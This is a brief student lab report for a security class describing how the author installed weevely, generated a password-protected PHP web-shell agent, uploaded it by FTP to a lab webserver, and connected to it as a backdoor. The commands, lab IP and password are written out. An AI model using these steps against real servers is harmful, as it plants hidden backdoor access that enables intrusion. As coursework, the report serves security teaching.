Kalvin Zachhuber
Professor Paligu
October 25 2024
Sec-335

In this lab we used the weevely web shell as a form of encoded backdoor for our pippin service. 

[Link to General Instructions on Weevely](https://www.hackercoolmagazine.com/weevely-web-shell-complete-guide/)

To use weevely, I first installed / updated it with **sudo apt install weevely**, created my agent using **weevely <password> /path/to/my/agent** , uploaded this agent to our pippin webserver using **ftp** **cd upload** **put name_of_agent.php**, exited ftp and finally, accessed the webshell using weevely **http://10.0.5.25//upload/champuser_2.php palentir**, 10.0.5.25 being the ip of the webserver, upload/champuser_2.php being the location of our webshell on the webserver, and palentir being the password used for pippin and for the generation of the agent. 

I very much enjoyed this assignment, it was straight forward and made a lot of practical sense as why to use it. 